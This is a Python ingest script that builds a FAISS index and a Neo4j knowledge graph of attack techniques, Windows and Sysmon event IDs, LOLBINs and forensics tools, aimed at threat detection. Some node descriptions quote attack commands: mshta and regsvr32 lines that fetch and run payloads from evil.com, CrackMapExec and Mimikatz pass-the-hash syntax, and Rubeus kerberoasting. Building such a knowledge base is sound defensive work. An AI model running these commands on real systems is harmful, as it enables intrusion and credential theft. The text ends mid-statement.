# =========================
# UPDATED INGEST.PY  (v3)
# =========================
# WHY THIS VERSION IS NEEDED:
#
# You added 8 new knowledge files covering:
#   windows_event_ids, active_directory_attacks, kerberos_attacks,
#   lolbins, network_forensics, persistence_techniques,
#   sysmon_detection, forensics_tools
#
# The previous ingest.py graph only had ~5 malware nodes and ~15 techniques.
# With 12 files now in /data, ~65% of graph queries still returned empty context
# because the new topics (Event IDs, Volatility, JA3, Sigma, etc.) had
# NO nodes in Neo4j, so retrieve_graph() fell through to the keyword fallback
# which also missed them.
#
# CHANGES IN THIS VERSION:
# 1. _infer_category() extended for all 8 new file types → correct metadata
# 2. Chunk size increased to 600 (new files use structured sections ~400-700 chars)
# 3. 80+ new typed nodes across 12 categories added to graph
# 4. 80+ new relationships with context properties
# 5. New node types: EventID, ForensicsTool, DetectionTool, NetworkTechnique,
#    SysmonEvent, Sigma, CredentialTechnique, KerberosTechnique
# 6. CYBER_ENTITIES dict in query.py must be updated to match new node names
#    (updated query.py is provided separately)
# =========================

import os
import re
from langchain_community.document_loaders import TextLoader
from langchain_text_splitters import RecursiveCharacterTextSplitter
from langchain_community.embeddings import HuggingFaceEmbeddings
from langchain_community.vectorstores import FAISS
from langchain.schema import Document
from neo4j_db import Neo4jHandler

# =========================
# LOAD ALL FILES
# =========================

def _infer_category(filename: str) -> str:
    name = filename.lower()
    if "ransomware" in name:         return "ransomware"
    elif "phishing" in name:         return "phishing"
    elif "mitre" in name:            return "mitre"
    elif "incident" in name:         return "incident_response"
    elif "windows_event" in name:    return "windows_events"
    elif "active_directory" in name: return "active_directory"
    elif "kerberos" in name:         return "kerberos"
    elif "lolbin" in name:           return "lolbins"
    elif "network_forensic" in name: return "network_forensics"
    elif "persistence" in name:      return "persistence"
    elif "sysmon" in name:           return "sysmon"
    elif "forensics_tool" in name:   return "forensics_tools"
    return "general"

documents = []

for file in os.listdir("data"):
    if file.endswith(".txt"):
        loader = TextLoader(f"data/{file}", encoding="utf-8")
        raw_docs = loader.load()
        for doc in raw_docs:
            doc.metadata["source_file"] = file
            doc.metadata["category"] = _infer_category(file)
        documents.extend(raw_docs)

print(f"Loaded Documents: {len(documents)}")

# =========================
# CHUNKING
# =========================
# WHY 600 chars: The new structured files use sections like:
# "Technique:", "Detection:", "Commands:" with ~400-700 char blocks.
# 600-char chunks keep each section whole. Overlap 120 bridges section headers.

text_splitter = RecursiveCharacterTextSplitter(
    chunk_size=600,
    chunk_overlap=120,
    separators=["\n\n", "\n", ". ", "! ", "? ", ", ", " "],
    length_function=len,
    add_start_index=True,
)

chunks = text_splitter.split_documents(documents)

for i, chunk in enumerate(chunks):
    chunk.metadata["chunk_id"] = i
    mitre_ids = re.findall(r"T\d{4}(?:\.\d{3})?", chunk.page_content)
    event_ids = re.findall(r"Event\s+(?:ID\s+)?(\d{3,4})", chunk.page_content)
    chunk.metadata["mitre_tags"] = mitre_ids
    chunk.metadata["event_id_tags"] = event_ids

print(f"Generated Chunks: {len(chunks)}")

# =========================
# EMBEDDINGS + FAISS
# =========================

embedding = HuggingFaceEmbeddings(model_name="all-MiniLM-L6-v2")
vectorstore = FAISS.from_documents(chunks, embedding)
vectorstore.save_local("faiss_index")
print("✅ Stored in FAISS!")

# =========================
# NEO4J SETUP
# =========================

db = Neo4jHandler()
db.run_query("MATCH (n) DETACH DELETE n")
print("✅ Old graph cleared")

# =========================
# HELPER FUNCTIONS
# =========================

def merge_node(db, label: str, name: str, **props):
    props_str = ", ".join(f"n.{k} = '{v}'" for k, v in props.items())
    set_clause = f"SET {props_str}" if props_str else ""
    db.run_query(f"""
        MERGE (n:{label} {{name: $name}})
        {set_clause}
    """, {"name": name})


def merge_rel(db, src_label: str, src_name: str,
              rel: str,
              dst_label: str, dst_name: str,
              context: str = ""):
    db.run_query(f"""
        MERGE (a:{src_label} {{name: $src}})
        MERGE (b:{dst_label} {{name: $dst}})
        MERGE (a)-[r:{rel}]->(b)
        SET r.context = $context
    """, {"src": src_name, "dst": dst_name, "context": context})


# =========================
# ── BLOCK 1: ORIGINAL NODES (preserved from v2)
# =========================

# Malware
merge_node(db, "Malware", "WannaCry",
           description="Ransomware worm that exploits EternalBlue/MS17-010 SMBv1 vulnerability")
merge_node(db, "Malware", "TrickBot",
           description="Banking trojan that steals credentials and enables lateral movement via SMB")

# Threat types
merge_node(db, "ThreatType", "Ransomware",
           description="Malware that encrypts files and demands ransom payment from victims")
merge_node(db, "ThreatType", "Phishing",
           description="Social engineering attack using fraudulent emails or websites to steal credentials")
merge_node(db, "ThreatType", "Botnet",
           description="Network of compromised hosts controlled via C2 infrastructure")

# Vulnerabilities
merge_node(db, "Vulnerability", "EternalBlue",
           description="NSA-developed exploit for MS17-010 SMBv1 buffer overflow, CVE-2017-0144",
           cve="CVE-2017-0144")
merge_node(db, "Vulnerability", "SMBv1",
           description="Legacy SMB protocol version 1, vulnerable to EternalBlue exploit")

# Core tools (original)
merge_node(db, "Tool", "Certutil",
           description="Windows LOLBIN: certutil -urlcache downloads files, -decode decodes base64 payloads. T1105, T1140")
merge_node(db, "Tool", "PowerShell",
           description="Windows scripting engine abused via -EncodedCommand, download cradles, IEX. T1059.001")
merge_node(db, "Tool", "WMI",
           description="Windows Management Instrumentation used for lateral movement and WMI event subscription persistence")
merge_node(db, "Tool", "Rubeus",
           description="Kerberos attack tool: kerberoast, asreproast, golden/silver ticket manipulation, S4U abuse")
merge_node(db, "Tool", "Mimikatz",
           description="Credential dumping tool: sekurlsa::logonpasswords extracts NTLM hashes from LSASS memory")

# Attack techniques (original)
merge_node(db, "AttackTechnique", "Kerberoasting",
           description="Requests Kerberos TGS tickets for SPN accounts, cracks RC4-encrypted tickets offline for service account passwords")
merge_node(db, "AttackTechnique", "LateralMovement",
           description="Adversary movement east-west through network using SMB, WMI, RDP, or pass-the-hash")
merge_node(db, "AttackTechnique", "CommandAndControl",
           description="Encrypted C2 channel for malware callbacks. Detected via JA3, beaconing interval analysis, NetFlow")
merge_node(db, "AttackTechnique", "SSHTunneling",
           description="SSH encrypted proxy channel routes attacker traffic through trusted hosts, bypasses network controls")
merge_node(db, "AttackTechnique", "CredentialDumping",
           description="Extracting NTLM hashes or plaintext passwords from LSASS, SAM database, or NTDS.dit")
merge_node(db, "AttackTechnique", "LOLBinExecution",
           description="Living-off-the-land: abusing signed Windows binaries (certutil, mshta, regsvr32, rundll32) to evade detection")

# Defenses (original)
defenses = [
    ("PatchManagement",          "Regularly applying security patches, especially MS17-010 for EternalBlue"),
    ("NetworkSegmentation",      "Isolating network zones with firewall rules to prevent lateral movement"),
    ("MFAEnforcement",           "Multi-factor authentication prevents credential-based attacks"),
    ("EDRMonitoring",            "Endpoint Detection and Response for behavioral anomaly detection"),
    ("SIEMCorrelation",          "Centralized log aggregation and correlation for threat detection"),
    ("OfflineBackup",            "Immutable offline backups enable recovery from ransomware without paying ransom"),
    ("PrivilegedAccessManagement","Restricting and monitoring privileged account usage, PAW, JIT"),
    ("SMBv1Disabled",            "Disabling legacy SMBv1 eliminates EternalBlue and NTLM relay attack surface"),
]
for name, desc in defenses:
    merge_node(db, "DefenseMeasure", name, description=desc)

# =========================
# ── BLOCK 2: NEW NODES — Windows Event IDs
# =========================

event_ids = [
    ("EventID_4624", "Successful logon event. Logon Type 3+NTLM = Pass-the-Hash indicator. Logon Type 10 = RDP lateral movement"),
    ("EventID_4625", "Failed logon. Sub-status 0xC000006A = valid username wrong password. Bulk = brute force or password spray T1110"),
    ("EventID_4688", "Process creation with command-line arguments. Primary detection for LOLBIN abuse, PowerShell, T1059, T1218"),
    ("EventID_4698", "Scheduled task created. Alert immediately on tasks pointing to non-standard binary paths. T1053.005"),
    ("EventID_4720", "New user account created. High-fidelity persistence indicator. Correlate with 4728/4732. T1136.001"),
    ("EventID_4728", "Member added to global security group. Alert when target is Domain Admins. T1098"),
    ("EventID_4732", "Member added to local security group. Alert when target is Administrators. T1098"),
    ("EventID_4769", "Kerberos TGS ticket requested. RC4 encryption type 0x17 = Kerberoasting indicator. T1558.003"),
    ("EventID_7045", "New service installed. Non-standard binary path = persistence or lateral movement. T1543.003"),
    ("EventID_4662", "Directory service object accessed. DRS GUID = DCSync attack. T1003.006"),
    ("EventID_4648", "Explicit credentials logon. Mimikatz sekurlsa::pth indicator. T1550.002"),
    ("EventID_4776", "NTLM credential validation on DC. Pass-the-Hash lateral movement detection"),
    ("EventID_4768", "Kerberos TGT requested. Pre-auth type 0 = AS-REP Roasting. T1558.004"),
    ("EventID_1102", "Security audit log cleared. Anti-forensics indicator. T1070.001"),
]
for name, desc in event_ids:
    merge_node(db, "EventID", name, description=desc)

# =========================
# ── BLOCK 3: NEW NODES — Active Directory Attacks
# =========================

merge_node(db, "AttackTechnique", "PassTheHash",
           description="Authenticates to remote services using NTLM hash without knowing plaintext password. T1550.002")
merge_node(db, "AttackTechnique", "PassTheTicket",
           description="Steals Kerberos tickets from LSASS memory and injects them for authentication. T1550.003")
merge_node(db, "AttackTechnique", "GoldenTicket",
           description="Forged TGT signed with KRBTGT hash. Grants any privileges, persists until KRBTGT rotated twice. T1558.001")
merge_node(db, "AttackTechnique", "SilverTicket",
           description="Forged TGS signed with service account hash. Bypasses DC entirely, stealthier than Golden Ticket. T1558.002")
merge_node(db, "AttackTechnique", "DCSync",
           description="Abuses AD replication protocol to extract all password hashes without running code on DC. T1003.006")
merge_node(db, "AttackTechnique", "NTLMRelay",
           description="Captures NTLM authentication via LLMNR/NBT-NS poisoning and relays to target. T1557.001")
merge_node(db, "AttackTechnique", "ASREPRoasting",
           description="Requests AS-REP for accounts without Kerberos pre-auth, cracks encrypted blob offline. T1558.004. No domain creds needed")
merge_node(db, "AttackTechnique", "OverpassTheHash",
           description="Converts NTLM hash to Kerberos TGT via AS-REQ. More powerful than PtH, generates Event 4768")
merge_node(db, "AttackTechnique", "KerberosDelegationAbuse",
           description="Abuses unconstrained/constrained delegation to impersonate users. RBCD attack if write on computer object")
merge_node(db, "AttackTechnique", "AdminSharesLateralMovement",
           description="Uses C$ ADMIN$ IPC$ shares over SMB for payload copy and execution. T1021.002. PsExec creates PSEXECSVC service")

# AD Tools
merge_node(db, "Tool", "CrackMapExec",
           description="Swiss army knife for Windows/AD pentest: SMB, WMI, LDAP, pass-the-hash, command execution")
merge_node(db, "Tool", "Impacket",
           description="Python AD attack suite: psexec, secretsdump, GetUserSPNs, GetNPUsers, wmiexec, ntlmrelayx")
merge_node(db, "Tool", "Responder",
           description="LLMNR/NBT-NS/mDNS poisoner for capturing NTLMv2 hashes. Used with ntlmrelayx for relay attacks")
merge_node(db, "Tool", "BloodHound",
           description="AD attack path visualization tool using graph theory. Identifies shortest paths to Domain Admin")
merge_node(db, "Tool", "PsExec",
           description="Sysinternals remote execution tool. Creates PSEXECSVC service on target. Generates Event 7045+4624")

# =========================
# ── BLOCK 4: NEW NODES — LOLBINs (expanded)
# =========================

merge_node(db, "Tool", "MSHTA",
           description="mshta.exe executes HTA files with VBScript/JScript. Remote HTA: mshta http://evil.com/payload.hta. T1218.005")
merge_node(db, "Tool", "Regsvr32",
           description="regsvr32 /s /u /i:http://evil.com/payload.sct scrobj.dll. Squiblydoo - bypasses AppLocker. T1218.010")
merge_node(db, "Tool", "Rundll32",
           description="rundll32.exe executes DLLs, runs javascript: inline code. Used for DLL side-loading T1574.002. T1218.011")
merge_node(db, "Tool", "BitsAdmin",
           description="bitsadmin /transfer downloads files from internet. Background Intelligent Transfer Service abuse. T1197")
merge_node(db, "Tool", "Wscript",
           description="wscript.exe executes VBScript/JScript files. Common malware delivery chain: email → .js → wscript")
merge_node(db, "Tool", "Cscript",
           description="cscript.exe console-based script host. Executes .vbs .js files for malware delivery")

# Download Cradle as technique node
merge_node(db, "AttackTechnique", "DownloadCradle",
           description="Using PowerShell IEX/DownloadString, certutil -urlcache, mshta, bitsadmin to pull payloads from C2. T1105")

# =========================
# ── BLOCK 5: NEW NODES — Network Forensics
# =========================

merge_node(db, "DetectionTechnique", "JA3Fingerprinting",
           description="TLS ClientHello MD5 hash identifies C2 frameworks. CobaltStrike: 51c64c77e60f3980eea90869b68c58a8. Tool: tshark, Zeek ssl.log")
merge_node(db, "DetectionTechnique", "BeaconingDetection",
           description="Statistical analysis of connection timing and byte count variance detects C2 polling. Low stdev = beacon. T1071.001")
merge_node(db, "DetectionTechnique", "DNSTunnelingDetection",
           description="High-entropy subdomains, bulk TXT queries, >40-char labels, >1000 queries/hour indicate DNS tunneling. T1071.004")
merge_node(db, "DetectionTechnique", "NetFlowAnalysis",
           description="Flow-level telemetry for exfiltration, lateral movement, port scanning. East-west SMB flows = lateral movement")
merge_node(db, "DetectionTechnique", "PCAPAnalysis",
           description="Full packet capture for retrospective analysis. tshark, Wireshark, tcpdump. Extracts JA3, credentials, files")

merge_node(db, "Tool", "Zeek",
           description="Network protocol analyzer generating structured logs: conn.log, dns.log, ssl.log, http.log, files.log")
merge_node(db, "Tool", "Wireshark",
           description="GUI PCAP analysis tool. Filters: ssl.handshake.type==1 for JA3, ntlmssp for credentials, smb2.cmd for lateral movement")
merge_node(db, "Tool", "Tcpdump",
           description="CLI packet capture: tcpdump -i eth0 -w capture.pcap. Ring buffer: -C 100 -G 3600 for continuous capture")

merge_node(db, "Malware", "CobaltStrike",
           description="Commercial C2 framework widely abused by attackers. JA3: 51c64c77e60f3980eea90869b68c58a8. Default beacon: 60s sleep")
merge_node(db, "AttackTechnique", "DomainFronting",
           description="CDN-based C2 evasion where SNI field differs from HTTP Host header. Bypasses domain-based firewall rules. T1090.004")
merge_node(db, "AttackTechnique", "DNSTunneling",
           description="Encodes C2 data in DNS subdomains/TXT records. Tools: dnscat2, iodine. Bypasses HTTP proxies. T1071.004")

# =========================
# ── BLOCK 6: NEW NODES — Persistence Techniques
# =========================

merge_node(db, "AttackTechnique", "RegistryRunKeys",
           description="HKCU/HKLM Run keys execute malware at logon. Sysmon Event 13 detects modifications. T1547.001")
merge_node(db, "AttackTechnique", "ScheduledTaskPersistence",
           description="Schtasks /create with /ru SYSTEM for privileged execution. Event 4698. XML in C:\\Windows\\System32\\Tasks. T1053.005")
merge_node(db, "AttackTechnique", "WMIPersistence",
           description="WMI event subscriptions (EventFilter+CommandLineEventConsumer) survive reboots. Sysmon Events 19-21. T1546.003")
merge_node(db, "AttackTechnique", "ServicePersistence",
           description="sc create installs malicious service at SYSTEM level. Event 7045. Binary in non-standard path = IOC. T1543.003")
merge_node(db, "AttackTechnique", "StartupFolderPersistence",
           description="Malware .lnk or .exe in C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup. T1547.001")
merge_node(db, "AttackTechnique", "IFEOHijack",
           description="Image File Execution Options Debugger key replaces accessibility tools with cmd.exe for SYSTEM shell at login. T1546.012")
merge_node(db, "AttackTechnique", "WinlogonHijack",
           description="Modifies Winlogon Userinit or Shell values for SYSTEM-level persistence at logon. T1547.004")

# =========================
# ── BLOCK 7: NEW NODES — Sysmon Detection
# =========================

sysmon_events = [
    ("SysmonEvent_1",  "Process creation with full command-line, parent, hash, GUID. Supersedes Event 4688"),
    ("SysmonEvent_3",  "Network connection from process. Critical for detecting C2 callbacks, certutil downloads"),
    ("SysmonEvent_7",  "Image/DLL loaded. Detects unsigned DLLs, DLL side-loading, injection artifacts"),
    ("SysmonEvent_8",  "CreateRemoteThread. Primary process injection detection. Src→Dst process relationship"),
    ("SysmonEvent_10", "Process access (OpenProcess). LSASS access with GrantedAccess 0x1010 = Mimikatz"),
    ("SysmonEvent_11", "File created. Detects malware drops, startup folder persistence, LSASS dump files"),
    ("SysmonEvent_13", "Registry value set. Monitors Run keys, Winlogon, IFEO for persistence. T1547.001"),
    ("SysmonEvent_19", "WMI event filter activity. WMI persistence detection. T1546.003"),
    ("SysmonEvent_20", "WMI event consumer activity. CommandLineEventConsumer = code execution trigger"),
    ("SysmonEvent_21", "WMI FilterToConsumer binding. Completes WMI persistence triad"),
    ("SysmonEvent_22", "DNS query from process. Detects C2 domain resolution, download cradles"),
    ("SysmonEvent_25", "Process tampering. Detects process hollowing and doppelgänging. T1055.012"),
]
for name, desc in sysmon_events:
    merge_node(db, "SysmonEvent", name, description=desc)

merge_node(db, "DetectionTechnique", "ParentChildAnalysis",
           description="Detects anomalous process trees: winword→powershell (macro), lsass→cmd (critical), mshta→powershell (LOLBIN chain)")
merge_node(db, "DetectionTechnique", "CommandLineAuditing",
           description="Monitors 4688/Sysmon Event 1 for: -EncodedCommand, -urlcache, vssadmin delete, sekurlsa, comsvcs MiniDump")
merge_node(db, "DetectionTechnique", "SigmaRules",
           description="Standardized YAML detection rules mapping to MITRE ATT&CK. Converted to Splunk/Elastic/Sentinel via sigma-cli")
merge_node(db, "DetectionTechnique", "AMSIDetection",
           description="Antimalware Scan Interface runtime PowerShell scanning. Bypassed via amsiInitFailed reflection - detected in Event 4104")

# =========================
# ── BLOCK 8: NEW NODES — Forensics Tools
# =========================

forensics_tools = [
    ("Volatility",   "Memory forensics framework. Plugins: pslist, psscan, malfind, netstat, hashdump, ssdt. v3 supports Windows/Linux/macOS"),
    ("WinPmem",      "Open-source memory acquisition tool. winpmem_x64.exe -o memory.raw. Produces raw physical memory dump"),
    ("FTKImager",    "Forensic disk imaging and analysis. Creates E01/RAW images with hash verification. Mounts images write-blocked"),
    ("Autopsy",      "Open-source disk forensics GUI (Sleuth Kit frontend). Timeline analysis, file carving, keyword search, YARA integration"),
    ("YARA",         "Malware pattern matching tool. Rule-based detection of malware families in files, processes, memory. Integrates with Volatility"),
    ("Plaso",        "log2timeline multi-source timeline creator. Correlates memory, disk, event logs, browser history into single timeline"),
    ("Volatility_Malfind", "vol.py malfind detects injected PE headers and shellcode in process memory. RWX region = shellcode indicator"),
    ("Volatility_PsScan",  "vol.py psscan scans raw memory for EPROCESS structures. Finds hidden processes unlinked by rootkits (DKOM)"),
]
for name, desc in forensics_tools:
    merge_node(db, "ForensicsTool", name, description=desc)

merge_node(db, "ForensicArtifact", "Prefetch",
           description="C:\\Windows\\Prefetch\\*.pf records executed applications with timestamps. Evidence of malware execution even if deleted")
merge_node(db, "ForensicArtifact", "Amcache",
           description="C:\\Windows\\AppCompat\\Programs\\Amcache.hve records program execution metadata including SHA1 hashes")
merge_node(db, "ForensicArtifact", "UsnJrnl",
           description="NTFS $UsnJrnl change journal records all file operations (create, delete, rename). Survives file deletion")
merge_node(db, "ForensicArtifact", "ShimCache",
           description="AppCompatCache in SYSTEM registry hive. Records last execution time of programs. Evidence even if event logs cleared")
merge_node(db, "ForensicArtifact", "LSSADump",
           description="LSASS memory dump file (lsass.dmp). Contains NTLM hashes, Kerberos tickets, plaintext passwords. Critical IOC")
merge_node(db, "ForensicArtifact", "PowerShellHistory",
           description="PSReadLine history: %APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt. Records all PS commands")

# =========================
# ── BLOCK 9: MITRE ATT&CK NODES (expanded from v2)
# =========================

mitre_techniques = [
    # Original
    ("T1486",     "Data Encrypted for Impact",             "Attacker encrypts data to interrupt availability, ransomware"),
    ("T1071",     "Application Layer Protocol",            "C2 over application-layer protocols to blend with normal traffic"),
    ("T1071.001", "Web Protocols",                         "HTTPS C2 beaconing. Detected via JA3, beaconing interval analysis"),
    ("T1071.004", "DNS",                                   "DNS tunneling C2. dnscat2, iodine. High-entropy subdomains, bulk TXT queries"),
    ("T1021",     "Remote Services",                       "Lateral movement via SMB, RDP, SSH, WinRM"),
    ("T1021.002", "SMB/Windows Admin Shares",              "Lateral movement using C$ ADMIN$ shares. PsExec creates PSEXECSVC"),
    ("T1059",     "Command and Scripting Interpreter",     "PowerShell, cmd, WMI, WScript abuse for execution"),
    ("T1059.001", "PowerShell",                            "PowerShell -EncodedCommand, IEX download cradles, AMSI bypass"),
    ("T1558.003", "Kerberoasting",                         "TGS ticket RC4 offline cracking for service account passwords. Event 4769"),
    ("T1558.004", "AS-REP Roasting",                       "Kerberos pre-auth disabled accounts. No creds needed. Event 4768 pre-auth type 0"),
    ("T1558.001", "Golden Ticket",                         "Forged TGT with KRBTGT hash. Any user, any privilege, persists until double rotation"),
    ("T1558.002", "Silver Ticket",                         "Forged TGS with service account hash. Bypasses DC, no KDC logging"),
    ("T1140",     "Deobfuscate/Decode Files",              "certutil -decode, PowerShell FromBase64String decode payloads"),
    ("T1105",     "Ingress Tool Transfer",                 "certutil -urlcache, PowerShell DownloadString, bitsadmin download cradles"),
    ("T1218",     "System Binary Proxy Execution",         "LOLBIN: certutil, mshta, regsvr32, rundll32, WScript bypass whitelisting"),
    ("T1218.005", "Mshta",                                 "mshta.exe executes remote HTA with VBScript/JScript. T1566.001 delivery common"),
    ("T1218.010", "Regsvr32",                              "Squiblydoo: regsvr32 /i:http://evil.sct scrobj.dll. Bypasses AppLocker"),
    ("T1218.011", "Rundll32",                              "rundll32 executes malicious DLLs, javascript: inline code"),
    ("T1136.001", "Create Local Account",                  "Backdoor account creation. Event 4720 + 4732 (added to Administrators)"),
    ("T1555.003", "Credentials from Web Browsers",         "TrickBot steals saved browser passwords"),
    ("T1053.005", "Scheduled Task",                        "Persistence via schtasks /create. Event 4698. XML in System32\\Tasks"),
    ("T1547.001", "Registry Run Keys",                     "HKCU/HKLM Run keys. Sysmon Event 13. Autoruns.exe for enumeration"),
    ("T1543.003", "Windows Service",                       "Malicious service at SYSTEM level. Event 7045. Binary path IOC"),
    ("T1546.003", "WMI Event Subscription",                "Fileless persistence. EventFilter+Consumer+Binding. Sysmon Events 19-21"),
    ("T1210",     "Exploitation of Remote Services",       "EternalBlue SMBv1 exploit for unauthenticated RCE lateral movement"),
    ("T1003.001", "LSASS Memory",                          "Mimikatz sekurlsa::logonpasswords, procdump lsass, comsvcs MiniDump"),
    ("T1003.006", "DCSync",                                "Replication protocol abuse to extract all AD hashes. Event 4662 + DRS GUID"),
    ("T1550.002", "Pass-the-Hash",                         "NTLM hash replay for authentication. Event 4624 LogonType 3 NTLM"),
    ("T1550.003", "Pass-the-Ticket",                       "Kerberos ticket injection from LSASS. Rubeus dump + ptt"),
    ("T1557.001", "LLMNR/NBT-NS Poisoning",               "Responder poisons broadcast resolution to capture NTLMv2 hashes"),
    ("T1027",     "Obfuscated Files or Information",       "Base64, char arrays, variable concatenation to evade static detection"),
    ("T1490",     "Inhibit System Recovery",               "vssadmin delete shadows, bcdedit /set bootstatuspolicy. Ransomware prep"),
    ("T1014",     "Rootkit",                               "DKOM hides processes from PsList. Detected via PsScan discrepancy in Volatility"),
    ("T1055",     "Process Injection",                     "Inject code into legitimate processes. Sysmon Events 8, 10, 25"),
    ("T1055.012", "Process Hollowing",                     "Create suspended process, replace code, resume. Sysmon Event 25"),
    ("T1574.002", "DLL Side-Loading",                      "Malicious DLL in same directory as legitimate app. Sysmon Event 7"),
    ("T1070",     "Indicator Removal",                     "Clear event logs (Event 1102), timestomping (Sysmon Event 2), delete artifacts"),
    ("T1566",     "Phishing",                              "Email-based initial access with malicious attachments or links"),
    ("T1566.001", "Spearphishing Attachment",              "Macro-embedded Office doc delivers TrickBot, ransomware, or RAT"),
    ("T1110",     "Brute Force",                           "Event 4625 bulk failures. Spray = low count per account across many users"),
    ("T1110.003", "Password Spraying",                     "Low-frequency spray across many accounts evades lockout. Event 4625 spread"),
    ("T1090.004", "Domain Fronting",                       "CDN C2 where SNI differs from HTTP Host header. Detected by proxy SNI vs Host"),
    ("T1098",     "Account Manipulation",                  "Adding accounts to privileged groups. Event 4728/4732. T1136 precursor"),
    ("T1134",     "Access Token Manipulation",             "Token impersonation or duplication for privilege escalation"),
    ("T1197",     "BITS Jobs",                             "BITSAdmin background transfer for stealthy file download. T1105 variant"),
]

for tid, name, desc in mitre_techniques:
    merge_node(db, "MitreTechnique", tid, full_name=name, description=desc)
    merge_node(db, "MitreTechnique", name, description=desc)
    merge_rel(db, "MitreTechnique", tid, "ALIAS_OF", "MitreTechnique", name)

# =========================
# ── BLOCK 10: RELATIONSHIPS (original preserved + new)
# =========================

# ── WannaCry chain
merge_rel(db, "Malware", "WannaCry", "EXPLOITS", "Vulnerability", "EternalBlue",
          context="WannaCry spreads by exploiting EternalBlue SMBv1 vulnerability MS17-010 CVE-2017-0144")
merge_rel(db, "Malware", "WannaCry", "EXPLOITS", "Vulnerability", "SMBv1",
          context="SMBv1 protocol enables EternalBlue buffer overflow for unauthenticated remote code execution")
merge_rel(db, "Malware", "WannaCry", "CLASSIFIED_AS", "ThreatType", "Ransomware",
          context="WannaCry encrypts files and demands Bitcoin ransom payment")
merge_rel(db, "Malware", "WannaCry", "IMPLEMENTS", "MitreTechnique", "T1486",
          context="WannaCry uses T1486 Data Encrypted for Impact")
merge_rel(db, "Malware", "WannaCry", "IMPLEMENTS", "MitreTechnique", "T1210",
          context="WannaCry auto-propagates via EternalBlue exploit T1210")
merge_rel(db, "Malware", "WannaCry", "USES", "AttackTechnique", "LateralMovement",
          context="WannaCry auto-propagates via SMB across subnets after initial infection")
merge_rel(db, "Malware", "WannaCry", "DETECTED_BY", "EventID", "EventID_7045",
          context="WannaCry installs DOUBLEPULSAR backdoor as service - detected via Event 7045")

# ── TrickBot chain
merge_rel(db, "Malware", "TrickBot", "STEALS", "AttackTechnique", "CredentialDumping",
          context="TrickBot uses browser credential harvesting T1555.003 and LSASS dumping")
merge_rel(db, "Malware", "TrickBot", "USES", "AttackTechnique", "CommandAndControl",
          context="TrickBot communicates to C2 over HTTPS on ports 443/447")
merge_rel(db, "Malware", "TrickBot", "IMPLEMENTS", "MitreTechnique", "T1555.003",
          context="TrickBot steals saved browser passwords via T1555.003")
merge_rel(db, "Malware", "TrickBot", "ENABLES", "AttackTechnique", "LateralMovement",
          context="After credential theft TrickBot moves laterally via SMB pass-the-hash")
merge_rel(db, "Malware", "TrickBot", "DELIVERS", "ThreatType", "Ransomware",
          context="TrickBot is commonly used as a precursor to ransomware deployment")

# ── Phishing chain
merge_rel(db, "ThreatType", "Phishing", "DELIVERS", "Malware", "TrickBot",
          context="Spear phishing emails deliver TrickBot-laden Word macro documents")
merge_rel(db, "ThreatType", "Phishing", "IMPLEMENTS", "MitreTechnique", "T1566.001",
          context="Phishing via malicious Office attachments: T1566.001")
merge_rel(db, "ThreatType", "Phishing", "DELIVERS", "ThreatType", "Ransomware",
          context="Phishing is the primary initial access vector for ransomware campaigns")

# ── CobaltStrike
merge_rel(db, "Malware", "CobaltStrike", "USES", "AttackTechnique", "CommandAndControl",
          context="CobaltStrike Beacon default 60s sleep, JA3 51c64c77e60f3980eea90869b68c58a8")
merge_rel(db, "Malware", "CobaltStrike", "DETECTED_BY", "DetectionTechnique", "JA3Fingerprinting",
          context="CobaltStrike default JA3 hash 51c64c77e60f3980eea90869b68c58a8 is well-known IOC")
merge_rel(db, "Malware", "CobaltStrike", "DETECTED_BY", "DetectionTechnique", "BeaconingDetection",
          context="CobaltStrike 60-second beacon interval detected via statistical time-delta analysis")
merge_rel(db, "Malware", "CobaltStrike", "IMPLEMENTS", "AttackTechnique", "ProcessInjection",
          context="CobaltStrike injects beacon DLL into remote processes for stealth")
merge_rel(db, "AttackTechnique", "CommandAndControl", "DETECTED_BY", "DetectionTechnique", "BeaconingDetection",
          context="Periodic beacon callbacks detected via low-variance time-delta and byte-count analysis")
merge_rel(db, "AttackTechnique", "CommandAndControl", "DETECTED_BY", "DetectionTechnique", "JA3Fingerprinting",
          context="JA3/JA3S TLS fingerprint identifies C2 framework regardless of server IP changes")

# ── Pass-the-Hash
merge_rel(db, "AttackTechnique", "PassTheHash", "IMPLEMENTS", "MitreTechnique", "T1550.002",
          context="NTLM hash replay authentication. Event 4624 LogonType 3 with NTLM Auth Package")
merge_rel(db, "AttackTechnique", "PassTheHash", "REQUIRES", "AttackTechnique", "CredentialDumping",
          context="PtH requires prior NTLM hash extraction from LSASS or SAM database")
merge_rel(db, "AttackTechnique", "PassTheHash", "USES", "Tool", "Mimikatz",
          context="Mimikatz sekurlsa::pth /user: /ntlm: /run: spawns process with stolen hash")
merge_rel(db, "AttackTechnique", "PassTheHash", "USES", "Tool", "CrackMapExec",
          context="crackmapexec smb SUBNET -u admin -H NTLM_HASH for network-wide PtH lateral movement")
merge_rel(db, "AttackTechnique", "PassTheHash", "DETECTED_BY", "EventID", "EventID_4624",
          context="Event 4624 LogonType 3 with Authentication_Package NTLM from unexpected source = PtH indicator")
merge_rel(db, "AttackTechnique", "PassTheHash", "ENABLES", "AttackTechnique", "LateralMovement",
          context="Pass-the-Hash authenticates to admin shares for lateral movement without cracking password")

# ── Kerberoasting / AS-REP
merge_rel(db, "AttackTechnique", "Kerberoasting", "IMPLEMENTS", "MitreTechnique", "T1558.003",
          context="Offline cracking of Kerberos TGS ticket hashes for service accounts")
merge_rel(db, "AttackTechnique", "Kerberoasting", "USES", "Tool", "Rubeus",
          context="Rubeus.exe kerberoast /outfile:hashes.txt extracts TGS hashes for offline cracking")
merge_rel(db, "AttackTechnique", "Kerberoasting", "USES", "Tool", "Impacket",
          context="GetUserSPNs.py enumerates SPNs and requests TGS tickets for offline cracking")
merge_rel(db, "AttackTechnique", "Kerberoasting", "DETECTED_BY", "EventID", "EventID_4769",
          context="Event 4769 with Ticket_Encryption_Type 0x17 (RC4) from non-service accounts = Kerberoasting")
merge_rel(db, "AttackTechnique", "Kerberoasting", "MITIGATED_BY", "DefenseMeasure", "PrivilegedAccessManagement",
          context="Managed service accounts (gMSA) with 240-char auto-rotating passwords prevent Kerberoasting")

merge_rel(db, "AttackTechnique", "ASREPRoasting", "IMPLEMENTS", "MitreTechnique", "T1558.004",
          context="No domain credentials required. Requests AS-REP for accounts with pre-auth disabled")
merge_rel(db, "AttackTechnique", "ASREPRoasting", "USES", "Tool", "Impacket",
